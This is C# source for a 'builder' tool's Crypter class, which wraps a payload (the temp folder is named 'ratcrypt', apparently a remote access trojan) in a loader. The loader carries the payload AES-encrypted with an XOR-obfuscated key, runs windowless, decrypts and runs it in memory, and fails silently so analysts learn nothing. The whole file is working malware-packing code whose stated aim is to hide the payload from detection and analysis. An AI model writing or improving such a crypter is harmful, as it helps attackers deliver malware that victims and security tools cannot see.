using System;
using System.CodeDom.Compiler;
using System.Globalization;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using Microsoft.CSharp;

namespace builder
{
    /// <summary>
    /// Wraps the patched payload in a loader that carries the assembly as AES-256 encrypted
    /// bytes appended to its own image.
    ///
    /// Why this shape: rewriting the PE resource table to hide the assembly needs a PE writer,
    /// and the payload is a single file with its own resources (plugins, the CPUID shim), so a
    /// true packer would have to re-emit the whole image. Appending a trailer and letting a
    /// tiny loader decrypt it keeps the payload byte-identical inside the container and needs
    /// no PE parser. Nothing is written to disk at run time; the loader decrypts into memory
    /// and hands the bytes to Assembly.Load.
    ///
    /// The loader is compiled from source with CodeDom at build time, so no binary stub is
    /// checked in and the key is unique per build. If the compiler is unavailable the caller
    /// keeps the unencrypted payload rather than failing the build.
    /// </summary>
    internal static class Crypter
    {
        private const int IvLength = 16;
        private const int LengthFieldSize = 4;
        private static readonly byte[] Magic = { 0x44, 0x52, 0x41, 0x54, 0x31, 0x36, 0x30, 0x00 };

        /// <summary>
        /// Builds <paramref name="outputPath"/> from <paramref name="payloadPath"/>. Returns
        /// false and fills <paramref name="note"/> when the loader could not be compiled.
        /// </summary>
        public static bool Apply(string payloadPath, string outputPath, out string note)
        {
            note = null;
            string work = Path.Combine(Path.GetTempPath(), "ratcrypt-" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(work);
            try
            {
                byte[] payload = File.ReadAllBytes(payloadPath);
                if (payload.Length < 1024)
                {
                    note = "payload too small to wrap";
                    return false;
                }
                byte[] key = new byte[32];
                byte[] iv = new byte[IvLength];
                using (RandomNumberGenerator rng = RandomNumberGenerator.Create())
                {
                    rng.GetBytes(key);
                    rng.GetBytes(iv);
                }
                byte[] encrypted = Encrypt(payload, key, iv);
                string stub = Path.Combine(work, "stub.exe");
                if (!CompileLoader(stub, key, out note))
                {
                    return false;
                }
                using (FileStream output = new FileStream(outputPath, FileMode.Create, FileAccess.Write))
                {
                    using (FileStream loader = File.OpenRead(stub))
                    {
                        loader.CopyTo(output);
                    }
                    output.Write(encrypted, 0, encrypted.Length);
                    output.Write(iv, 0, iv.Length);
                    byte[] length = BitConverter.GetBytes(encrypted.Length);
                    output.Write(length, 0, length.Length);
                    output.Write(Magic, 0, Magic.Length);
                }
                return true;
            }
            catch (Exception error)
            {
                note = error.Message;
                return false;
            }
            finally
            {
                try
                {
                    if (Directory.Exists(work)) Directory.Delete(work, true);
                }
                catch (IOException)
                {
                    // a locked temp file is not worth failing a successful build over
                }
            }
        }

        /// <summary>AES-256-CBC. PKCS7 pads the final block, so the loader needs no length math.</summary>
        private static byte[] Encrypt(byte[] data, byte[] key, byte[] iv)
        {
            using (Aes aes = Aes.Create())
            using (ICryptoTransform transform = aes.CreateEncryptor(key, iv))
            {
                return transform.TransformFinalBlock(data, 0, data.Length);
            }
        }

        /// <summary>
        /// Compiles the loader with the framework's own C# compiler. A winexe target keeps the
        /// container silent, matching the payload. Compiler diagnostics land in the note so a
        /// failed build says why instead of silently saving the plain payload.
        /// </summary>
        private static bool CompileLoader(string outputPath, byte[] key, out string note)
        {
            note = null;
            string source = LoaderSource.Replace("__KEY__", KeyLiteral(key));
            using (CSharpCodeProvider provider = new CSharpCodeProvider())
            {
                CompilerParameters options = new CompilerParameters();
                options.GenerateExecutable = true;
                options.GenerateInMemory = false;
                options.OutputAssembly = outputPath;
                options.CompilerOptions = "/optimize+ /target:winexe /platform:anycpu";
                options.ReferencedAssemblies.Add("System.dll");
                options.ReferencedAssemblies.Add("System.Core.dll");
                CompilerResults results = provider.CompileAssemblyFromSource(options, source);
                if (!results.Errors.HasErrors) return true;
                StringBuilder errors = new StringBuilder();
                foreach (CompilerError error in results.Errors)
                {
                    if (error.IsWarning) continue;
                    if (errors.Length > 0) errors.Append("; ");
                    errors.Append(error.ErrorText);
                }
                note = errors.Length == 0 ? "loader compilation failed" : errors.ToString();
                return false;
            }
        }

        /// <summary>C# array literal for the obfuscated key.</summary>
        private static string KeyLiteral(byte[] key)
        {
            StringBuilder literal = new StringBuilder();
            for (int index = 0; index < key.Length; index++)
            {
                if (index > 0) literal.Append(", ");
                literal.Append("0x");
                literal.Append((key[index] ^ 0x5A).ToString("X2", CultureInfo.InvariantCulture));
            }
            return literal.ToString();
        }

        /// <summary>
        /// The loader. It reads the trailer from its own file, checks the magic, decrypts and
        /// runs the payload's entry point in memory. Every failure path returns silently: a
        /// loader that shows an error dialog is a loader that tells an analyst what it is.
        /// </summary>
        private const string LoaderSource = @"
using System;
using System.IO;
using System.Reflection;
using System.Security.Cryptography;

internal static class Stub
{
    private static readonly byte[] Magic = { 0x44, 0x52, 0x41, 0x54, 0x31, 0x36, 0x30, 0x00 };
    private static readonly byte[] KeyBlob = { __KEY__ };

    private static void Main()
    {
        try
        {
            byte[] iv;
            byte[] data = ReadTrailer(Assembly.GetExecutingAssembly().Location, out iv);
            if (data == null) return;
            byte[] key = new byte[32];
            for (int i = 0; i < key.Length; i++) key[i] = (byte)(KeyBlob[i] ^ 0x5A);
            byte[] assembly;
            using (Aes aes = Aes.Create())
            using (ICryptoTransform transform = aes.CreateDecryptor(key, iv))
            {
                assembly = transform.TransformFinalBlock(data, 0, data.Length);
            }
            MethodInfo entry = Assembly.Load(assembly).EntryPoint;
            if (entry == null) return;
            object[] arguments = entry.GetParameters().Length == 0
                ? new object[0]
                : new object[] { new string[0] };
            entry.Invoke(null, arguments);
        }
        catch
        {
            // no console, no dialog, no file
        }
    }

    private static byte[] ReadTrailer(string path, out byte[] iv)
    {
        iv = null;
        using (FileStream stream = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.Read))
        {
            long minimum = Magic.Length + 4 + 16;
            if (stream.Length < minimum + 1) return null;
            byte[] magic = new byte[Magic.Length];
            stream.Seek(-Magic.Length, SeekOrigin.End);
            if (stream.Read(magic, 0, magic.Length) != magic.Length) return null;
            for (int i = 0; i < magic.Length; i++)
            {
                if (magic[i] != Magic[i]) return null;
            }
            stream.Seek(-(Magic.Length + 4), SeekOrigin.End);
            byte[] lengthBytes = new byte[4];
            if (stream.Read(lengthBytes, 0, 4) != 4) return null;
            int length = BitConverter.ToInt32(lengthBytes, 0);
            if (length <= 0) return null;
            iv = new byte[16];
            stream.Seek(-(Magic.Length + 4 + 16), SeekOrigin.End);
            if (stream.Read(iv, 0, 16) != 16) return null;
            long dataStart = stream.Length - (Magic.Length + 4 + 16 + length);
            if (dataStart < 0) return null;
            stream.Seek(dataStart, SeekOrigin.Begin);
            byte[] data = new byte[length];
            int read = 0;
            while (read < length)
            {
                int chunk = stream.Read(data, read, length - read);
                if (chunk <= 0) return null;
                read += chunk;
            }
            return data;
        }
    }
}
";
    }
}
